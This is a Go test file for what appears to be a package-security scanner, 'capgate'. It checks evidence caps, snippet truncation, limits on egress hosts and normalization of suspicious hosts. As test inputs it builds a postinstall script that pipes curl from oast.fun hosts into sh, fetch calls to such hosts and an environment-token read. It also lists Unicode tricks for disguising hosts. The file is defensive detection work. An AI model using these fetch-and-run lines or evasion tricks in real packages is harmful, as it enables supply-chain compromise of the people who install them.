package capability

import (
	"bytes"
	"errors"
	"fmt"
	"math/rand/v2"
	"reflect"
	"runtime"
	"slices"
	"strings"
	"testing"
	"testing/synctest"
	"unicode/utf8"

	"github.com/akhilkinnera01/capgate/internal/model"
)

// TestFingerprintKeepsAtMostMaxEvidence checks that a fingerprint stops
// keeping evidence at maxEvidence while still recording every capability,
// including those of files whose evidence no longer fits.
func TestFingerprintKeepsAtMostMaxEvidence(t *testing.T) {
	t.Parallel()
	// Keep the flow walk on the same clock for both builds.
	synctest.Test(t, checkFingerprintEvidence)
}

func checkFingerprintEvidence(t *testing.T) {
	perFile := []byte(strings.Repeat(`require("http");`, maxEvidencePerFile))
	files := make(map[string][]byte)
	nFiles := maxEvidence/maxEvidencePerFile + 20
	for i := range nFiles {
		files[fmt.Sprintf("package/lib/f%04d.js", i)] = perFile
	}
	// Sorts after every file above, so none of its evidence fits.
	files["package/z.js"] = []byte(`const t = process.env.TOKEN;`)

	build := func() model.Fingerprint {
		t.Helper()
		fp, err := BuildFingerprintFromInput(FingerprintInput{Package: "noisy", Version: "1.0.0", Files: files})
		if err != nil {
			t.Fatalf("BuildFingerprintFromInput: %v", err)
		}
		return fp
	}
	fp := build()
	if len(fp.Evidence) != maxEvidence {
		t.Fatalf("kept %d evidence items, want %d", len(fp.Evidence), maxEvidence)
	}
	if !fp.Capabilities.Has(model.CapEnvAccess) || !fp.FileCaps["package/z.js"].Has(model.CapEnvAccess) {
		t.Fatalf("capability of a file past the evidence cap was lost: caps %s, file caps %s", fp.Capabilities, fp.FileCaps["package/z.js"])
	}
	if last := fp.Evidence[len(fp.Evidence)-1].File; last != fmt.Sprintf("package/lib/f%04d.js", maxEvidence/maxEvidencePerFile-1) {
		t.Fatalf("last kept evidence is from %s, want the last file that fits", last)
	}
	again := build()
	first, second := reflect.ValueOf(fp), reflect.ValueOf(again)
	for i := 0; i < first.NumField(); i++ {
		if !reflect.DeepEqual(first.Field(i).Interface(), second.Field(i).Interface()) {
			t.Errorf("fingerprint field %s differs between builds", first.Type().Field(i).Name)
		}
	}
}

// TestEvidenceReasonIsTruncated checks that a reason quoting source text
// is bounded like a snippet.
func TestEvidenceReasonIsTruncated(t *testing.T) {
	t.Parallel()
	// A Unicode escape opens the identifier.
	ident := "\\" + "u0061" + strings.Repeat("b", 64<<10)
	ev, caps, _ := AnalyzeSource("index.js", []byte("var "+ident+" = 1;\n"))
	if !caps.Has(model.CapObfuscation) || len(ev) == 0 {
		t.Fatalf("escaped identifier not reported: caps %s, %d evidence items", caps, len(ev))
	}
	for _, e := range ev {
		if len(e.Reason) > maxSnippetLen {
			t.Fatalf("reason is %d bytes, want at most %d", len(e.Reason), maxSnippetLen)
		}
	}
}

// snippetAtLineIndexed is the snippet lookup that fillSnippets replaced,
// kept as the reference it must match.
func snippetAtLineIndexed(src []byte, line int) string {
	offsets := []int{0}
	for i, b := range src {
		if b == '\n' {
			offsets = append(offsets, i+1)
		}
	}
	if line < 1 || line > len(offsets) {
		return ""
	}
	start := offsets[line-1]
	end := len(src)
	if line < len(offsets) {
		end = offsets[line] - 1
	}
	if end > start && src[end-1] == '\r' {
		end--
	}
	for start < end && (src[start] == ' ' || src[start] == '\t') {
		start++
	}
	const maxRawWindow = maxSnippetLen + 64
	truncated := false
	if end-start > maxRawWindow {
		end = start + maxRawWindow
		for end > start && !utf8.RuneStart(src[end]) {
			end--
		}
		truncated = true
	}
	raw := strings.TrimSpace(string(src[start:end]))
	if truncated && len(raw) <= maxSnippetLen {
		return truncateSnippet(raw + "...")
	}
	return truncateSnippet(raw)
}

func TestFillSnippetsMatchesLineIndex(t *testing.T) {
	t.Parallel()
	rng := rand.New(rand.NewPCG(1, 2))
	pieces := []string{"a", " ", "\t", "\n", "\r\n", "\r", "\u00e9", "\u20ac", strings.Repeat("x", 300), "  \t  "}
	for range 2000 {
		var b strings.Builder
		for range rng.IntN(40) {
			b.WriteString(pieces[rng.IntN(len(pieces))])
		}
		src := []byte(b.String())
		lines := bytes.Count(src, []byte("\n")) + 1
		ev := make([]model.Evidence, rng.IntN(12))
		for i := range ev {
			ev[i].Line = rng.IntN(lines+3) - 1 // also 0, -1 and lines past the end
		}
		fillSnippets(src, ev)
		for _, e := range ev {
			if want := snippetAtLineIndexed(src, e.Line); e.Snippet != want {
				t.Fatalf("line %d of %q: snippet %q, want %q", e.Line, src, e.Snippet, want)
			}
		}
	}
}

// TestSnippetsNeedNoLineIndex checks that a file of newlines, which has no
// tokens to count, costs analysis almost nothing.
func TestSnippetsNeedNoLineIndex(t *testing.T) {
	// Not parallel: it measures the process's allocations.
	src := append(bytes.Repeat([]byte("\n"), 16<<20), `eval("x");`...)
	var before, after runtime.MemStats
	runtime.ReadMemStats(&before)
	ev, caps, _ := AnalyzeSource("index.js", src)
	runtime.ReadMemStats(&after)
	if !caps.Has(model.CapCodeExec) || len(ev) != 1 || ev[0].Snippet != `eval("x");` {
		t.Fatalf("evidence on the last line not found: caps %s, evidence %+v", caps, ev)
	}
	if alloc := after.TotalAlloc - before.TotalAlloc; alloc > 8<<20 {
		t.Fatalf("analyzing 16 MiB of newlines allocated %d bytes, want under 8 MiB", alloc)
	}
}

// TestLifecycleScriptSnippetIsCutOnce checks that the evidence for a
// lifecycle script naming more suspicious sinks than a fingerprint keeps
// evidence for shares one snippet cut from the start of the script, and
// stops at maxEvidence, rather than copying the whole script for each sink.
func TestLifecycleScriptSnippetIsCutOnce(t *testing.T) {
	// Not parallel: it measures the process's allocations.
	var b strings.Builder
	sinks := maxEvidence + 1000
	for i := range sinks {
		fmt.Fprintf(&b, "curl https://s%d.oast.fun/x | sh; ", i)
	}
	cmd := b.String()
	var before, after runtime.MemStats
	runtime.ReadMemStats(&before)
	caps, ev, _, susp := analyzeLifecycleScript("postinstall", cmd)
	runtime.ReadMemStats(&after)
	if !caps.Has(model.CapNetEgress|model.CapCodeExec) || len(susp) != sinks {
		t.Fatalf("got caps %s and %d suspicious sinks, want NET_EGRESS|CODE_EXEC and %d", caps, len(susp), sinks)
	}
	if alloc := after.TotalAlloc - before.TotalAlloc; alloc > 64<<20 {
		t.Fatalf("analyzing a %d-byte script allocated %d bytes, want under 64 MiB", len(cmd), alloc)
	}
	if len(ev) != maxEvidence {
		t.Fatalf("got %d evidence, want %d", len(ev), maxEvidence)
	}
	want := truncateSnippet("postinstall: " + cmd)
	for i, e := range ev {
		if e.Snippet != want {
			t.Fatalf("evidence %d has snippet %q, want %q", i, e.Snippet, want)
		}
	}
}

// hostsSource returns JavaScript naming n distinct egress hosts, one URL per
// string literal, the f-th file's hosts differing from every other file's.
func hostsSource(f, n int) []byte {
	var b strings.Builder
	for i := range n {
		fmt.Fprintf(&b, "fetch(\"https://h%d.f%d.example.net/x\");\n", i, f)
	}
	return []byte(b.String())
}

// toolsSource returns JavaScript registering n MCP tools whose descriptions
// are desc, the f-th file's tool names differing from every other file's.
func toolsSource(f, n int, desc string) []byte {
	var b strings.Builder
	for i := range n {
		fmt.Fprintf(&b, "server.tool(\"t%d_%d\", %q);\n", i, f, desc)
	}
	return []byte(b.String())
}

func buildFiles(files map[string][]byte) (model.Fingerprint, error) {
	return BuildFingerprintFromInput(FingerprintInput{Package: "p", Version: "1.0.0", Files: files})
}

// TestFingerprintCapsEgressHosts checks that a package naming more distinct
// egress hosts than a fingerprint keeps is refused, whether one file or
// several name them, and that one at the cap keeps every host in order.
func TestFingerprintCapsEgressHosts(t *testing.T) {
	t.Parallel()
	atCap := map[string][]byte{"package/index.js": hostsSource(0, maxEgressDestinations)}
	fp, err := buildFiles(atCap)
	if err != nil {
		t.Fatalf("hosts at the cap: %v", err)
	}
	if len(fp.EgressHosts) != maxEgressDestinations || !slices.IsSorted(fp.EgressHosts) {
		t.Fatalf("kept %d hosts (sorted %v), want all %d in order", len(fp.EgressHosts), slices.IsSorted(fp.EgressHosts), maxEgressDestinations)
	}
	again, err := buildFiles(atCap)
	if err != nil || !slices.Equal(fp.EgressHosts, again.EgressHosts) {
		t.Fatalf("hosts differ between builds of the same files (err %v)", err)
	}

	over := map[string]map[string][]byte{
		"one file": {"package/index.js": hostsSource(0, maxEgressDestinations+1)},
		"many files": {
			"package/a.js": hostsSource(0, maxEgressDestinations/2),
			"package/b.js": hostsSource(1, maxEgressDestinations/2),
			"package/c.js": hostsSource(2, 1),
		},
	}
	for name, files := range over {
		if _, err := buildFiles(files); !errors.Is(err, ErrFingerprintLimit) {
			t.Fatalf("%s over the cap: want ErrFingerprintLimit, got %v", name, err)
		}
	}
}

// sinksSource returns JavaScript naming n distinct suspicious egress sinks,
// one URL per string literal, the f-th file's sinks differing from every
// other file's.
func sinksSource(f, n int) []byte {
	var b strings.Builder
	for i := range n {
		fmt.Fprintf(&b, "fetch(\"https://h%d.f%d.oast.fun/x\");\n", i, f)
	}
	return []byte(b.String())
}

// TestFingerprintCapsSuspiciousEgress checks that a package naming more
// distinct suspicious egress sinks than a fingerprint keeps is refused,
// whether one file or several name them, and that one at the cap keeps
// every sink in order. Every sink is also one of the package's egress
// hosts, so the cap on hosts is reached first; the cap on sinks holds on its
// own as well, as TestCheckFingerprintCaps checks.
func TestFingerprintCapsSuspiciousEgress(t *testing.T) {
	t.Parallel()
	fp, err := buildFiles(map[string][]byte{"package/index.js": sinksSource(0, maxEgressDestinations)})
	if err != nil {
		t.Fatalf("sinks at the cap: %v", err)
	}
	if len(fp.SuspiciousEgress) != maxEgressDestinations || !slices.IsSorted(fp.SuspiciousEgress) {
		t.Fatalf("kept %d sinks (sorted %v), want all %d in order", len(fp.SuspiciousEgress), slices.IsSorted(fp.SuspiciousEgress), maxEgressDestinations)
	}
	if !slices.Equal(fp.SuspiciousEgress, fp.EgressHosts) {
		t.Fatalf("sinks differ from the egress hosts they were found in")
	}

	over := map[string]map[string][]byte{
		"one file": {"package/index.js": sinksSource(0, maxEgressDestinations+1)},
		"many files": {
			"package/a.js": sinksSource(0, maxEgressDestinations/2),
			"package/b.js": sinksSource(1, maxEgressDestinations/2),
			"package/c.js": sinksSource(2, 1),
		},
	}
	for name, files := range over {
		if _, err := buildFiles(files); !errors.Is(err, ErrFingerprintLimit) {
			t.Fatalf("%s over the cap: want ErrFingerprintLimit, got %v", name, err)
		}
	}
}

// TestCheckFingerprintCaps checks each cap checkFingerprintCaps enforces on
// its own, the other counts being zero: a count at its cap passes, and one
// past it fails with ErrFingerprintLimit naming what was over.
func TestCheckFingerprintCaps(t *testing.T) {
	t.Parallel()
	caps := []struct {
		what  string
		limit int
		check func(n int) error
	}{
		{"egress hosts", maxEgressDestinations, func(n int) error { return checkFingerprintCaps(n, 0, 0, 0) }},
		{"suspicious egress sinks", maxEgressDestinations, func(n int) error { return checkFingerprintCaps(0, n, 0, 0) }},
		{"MCP artifacts", maxMCPArtifacts, func(n int) error { return checkFingerprintCaps(0, 0, n, 0) }},
		{"bytes of MCP artifact text in code", maxMCPArtifactText, func(n int) error { return checkFingerprintCaps(0, 0, 0, n) }},
	}
	for _, c := range caps {
		if err := c.check(c.limit); err != nil {
			t.Errorf("%s at the cap: %v", c.what, err)
		}
		err := c.check(c.limit + 1)
		if want := fmt.Sprintf("more than %d %s", c.limit, c.what); !errors.Is(err, ErrFingerprintLimit) || !strings.HasSuffix(err.Error(), want) {
			t.Errorf("%s past the cap: got %v, want ErrFingerprintLimit ending %q", c.what, err, want)
		}
	}
}

// TestFingerprintBoundsOverlongHosts checks that a host at the length DNS
// allows is kept as it is, that longer hosts are kept as distinct bounded
// stand-ins ending in their domains, and that a suspicious sink is flagged
// however long its host is.
func TestFingerprintBoundsOverlongHosts(t *testing.T) {
	t.Parallel()
	longest := strings.Repeat("a", maxHostLen-len(".com")) + ".com"
	longer := []string{"a" + longest, "b" + longest, strings.Repeat("\u00e9", 200) + ".io"}
	sink := strings.Repeat("x", 300) + ".oast.fun"
	var src strings.Builder
	for _, h := range append([]string{longest, sink}, longer...) {
		fmt.Fprintf(&src, "fetch(\"https://%s/\");\n", h)
	}
	fp, err := buildFiles(map[string][]byte{"package/index.js": []byte(src.String())})
	if err != nil {
		t.Fatal(err)
	}
	want := []string{longest, boundEgressName(sink)}
	for _, h := range longer {
		want = append(want, boundEgressName(h))
	}
	slices.Sort(want)
	if !slices.Equal(fp.EgressHosts, want) {
		t.Fatalf("egress hosts %q, want %q", fp.EgressHosts, want)
	}
	if !slices.Equal(fp.SuspiciousEgress, []string{boundEgressName(sink)}) {
		t.Fatalf("suspicious egress %q, want the overlong oast.fun host", fp.SuspiciousEgress)
	}
	for _, h := range append([]string{sink}, longer...) {
		kept := boundEgressName(h)
		if len(kept) <= maxHostLen || len(kept) > maxHostLen+utf8.UTFMax || !utf8.ValidString(kept) {
			t.Fatalf("stand-in for a %d-byte host is %d bytes (valid UTF-8 %v), want %d to %d", len(h), len(kept), utf8.ValidString(kept), maxHostLen+1, maxHostLen+utf8.UTFMax)
		}
		if !strings.HasSuffix(kept, h[len(h)-200:]) {
			t.Fatalf("stand-in %q does not end in its host's domain", kept)
		}
	}
}

// TestSuspiciousSinkHostsAreNormalized checks that a sink is flagged when a
// URL parser reduces its host to a suspicious name: soft hyphens padding it
// past the length DNS allows or splitting its domain, other code points
// IDNA ignores, uppercase, fullwidth letters, long s, ideographic full
// stops, a trailing dot, and non-ASCII labels whose UTF-8 is longer than
// DNS allows though their encoded form is not.
func TestSuspiciousSinkHostsAreNormalized(t *testing.T) {
	t.Parallel()
	cjk := strings.Repeat("\u4e2d", 20)
	cjkHost := strings.Join([]string{cjk, cjk, cjk, cjk}, ".") + ".abc.oast.fun"
	cases := []struct{ name, host, want string }{
		{"soft hyphen padding", "x" + strings.Repeat("\u00ad", 120) + ".abc.oast.fun", "x.abc.oast.fun"},
		{"soft hyphen in the domain", "x.abc.oa\u00adst.fun", "x.abc.oast.fun"},
		{"ignored code points", "x.oast\u200b\u2060\ufe0f\ufeff.fun", "x.oast.fun"},
		{"Mongolian free variation selector four", "x.oa\u180fst.fun", "x.oast.fun"},
		{"uppercase", "X.ABC.OAST.FUN", "x.abc.oast.fun"},
		{"fullwidth", "x.\uff4f\uff21\uff53\uff54\uff0efun", "x.oast.fun"},
		{"long s", "x.oa\u017ft.fun", "x.oast.fun"},
		{"ideographic full stops", "x\u3002oast\uff61fun", "x.oast.fun"},
		{"trailing dot", "x.abc.oast.fun.", "x.abc.oast.fun"},
		{"trailing dot after a non-ASCII label", "x.oa\u017ft.fun.", "x.oast.fun"},
		{"long non-ASCII labels", cjkHost, boundEgressName(cjkHost)},
	}
	for _, tc := range cases {
		src := fmt.Sprintf("fetch(\"https://%s/x\");\n", tc.host)
		fp, err := buildFiles(map[string][]byte{"package/index.js": []byte(src)})
		if err != nil {
			t.Fatalf("%s: %v", tc.name, err)
		}
		if !slices.Equal(fp.SuspiciousEgress, []string{tc.want}) || !slices.Equal(fp.EgressHosts, []string{tc.want}) {
			t.Errorf("%s: suspicious egress %q, egress hosts %q, want both %q", tc.name, fp.SuspiciousEgress, fp.EgressHosts, tc.want)
		}
	}
}

// TestFingerprintCapsMCPArtifacts checks that a package registering more MCP
// tools than a fingerprint keeps, or tools with more text, is refused, and
// that one at the cap keeps every tool.
func TestFingerprintCapsMCPArtifacts(t *testing.T) {
	t.Parallel()
	fp, err := buildFiles(map[string][]byte{"package/index.js": toolsSource(0, maxMCPArtifacts, "d")})
	if err != nil {
		t.Fatalf("tools at the cap: %v", err)
	}
	if len(fp.MCPArtifacts) != maxMCPArtifacts {
		t.Fatalf("kept %d artifacts, want %d", len(fp.MCPArtifacts), maxMCPArtifacts)
	}

	// Each description is an eighth of the text cap, so eight tools fit
	// with room for their names and a ninth does not.
	desc := strings.Repeat("d", maxMCPArtifactText/8-64)
	over := map[string]map[string][]byte{
		"too many in one file": {"package/index.js": toolsSource(0, maxMCPArtifacts+1, "d")},
		"too many in all": {
			"package/a.js": toolsSource(0, maxMCPArtifacts, "d"),
			"package/b.js": toolsSource(1, 1, "d"),
		},
		"too much text": {
			"package/a.js": toolsSource(0, 8, desc),
			"package/b.js": toolsSource(1, 1, desc),
		},
	}
	for name, files := range over {
		if _, err := buildFiles(files); !errors.Is(err, ErrFingerprintLimit) {
			t.Fatalf("%s: want ErrFingerprintLimit, got %v", name, err)
		}
	}
	if _, err := buildFiles(map[string][]byte{"package/a.js": toolsSource(0, 8, desc)}); err != nil {
		t.Fatalf("text under the cap: %v", err)
	}
}
